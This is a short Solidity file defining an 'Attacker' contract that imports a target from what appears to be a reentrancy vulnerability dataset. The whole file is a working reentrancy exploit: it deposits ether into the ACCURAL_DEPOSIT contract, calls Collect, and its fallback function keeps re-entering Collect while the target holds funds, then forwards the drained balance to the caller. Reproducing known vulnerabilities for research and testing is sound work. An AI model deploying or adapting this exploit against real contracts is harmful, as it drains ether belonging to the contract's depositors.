pragma solidity ^0.4.24;

import "../dataset/reentrancy/0x4320e6f8c05b27ab4707cd1f6d5ce6f3e4b3a5a1.sol";

contract Attacker
{
    ACCURAL_DEPOSIT public target;
    uint public amount;

    function Attacker(address _target) public {
        target = ACCURAL_DEPOSIT(_target);
    }

    function attack() public payable {
        amount = msg.value;
        target.Deposit.value(msg.value)();
        target.Collect(amount);
    }

    function collect() public {
        msg.sender.transfer(address(this).balance);
    }

    function() public payable {
        if (address(target).balance >= amount) {
            target.Collect(amount);
        }
    }
}
